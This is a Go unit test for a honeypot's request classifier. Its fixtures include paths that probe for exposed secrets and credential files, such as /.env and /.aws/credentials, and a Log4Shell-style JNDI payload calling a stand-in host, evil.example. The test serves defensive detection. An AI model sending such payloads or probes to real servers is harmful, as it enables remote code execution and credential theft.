package honeypot

import "testing"

func TestClassifyProbe(t *testing.T) {
	cases := []struct {
		method  string
		path    string
		payload string
		want    string
	}{
		{"GET", "/.env", "", "env_secret_probe"},
		{"GET", "/api/.aws/credentials", "", "env_secret_probe"},
		{"GET", "/.git/config", "", "git_exposure"},
		{"GET", "/wp-login.php", "", "wordpress_probe"},
		{"POST", "/xmlrpc.php", "", "wordpress_probe"},
		{"GET", "/phpmyadmin/", "", "admin_panel"},
		{"GET", "/actuator/env", "", "admin_panel"},
		{"POST", "/cgi-bin/luci", "", "rce_exploit"},
		{"POST", "/api/submit", "${jndi:ldap://evil.example/a}", "rce_exploit"},
		{"GET", "/", "", "unmapped_host"},
		{"GET", "/robots.txt", "", "unmapped_host"},
		{"GET", "/random-scan-404", "", "scanner_recon"},
	}

	for _, tc := range cases {
		got := ClassifyProbe(tc.method, tc.path, tc.payload)
		if got != tc.want {
			t.Errorf("ClassifyProbe(%q, %q, %q) = %q, want %q", tc.method, tc.path, tc.payload, got, tc.want)
		}
	}
}
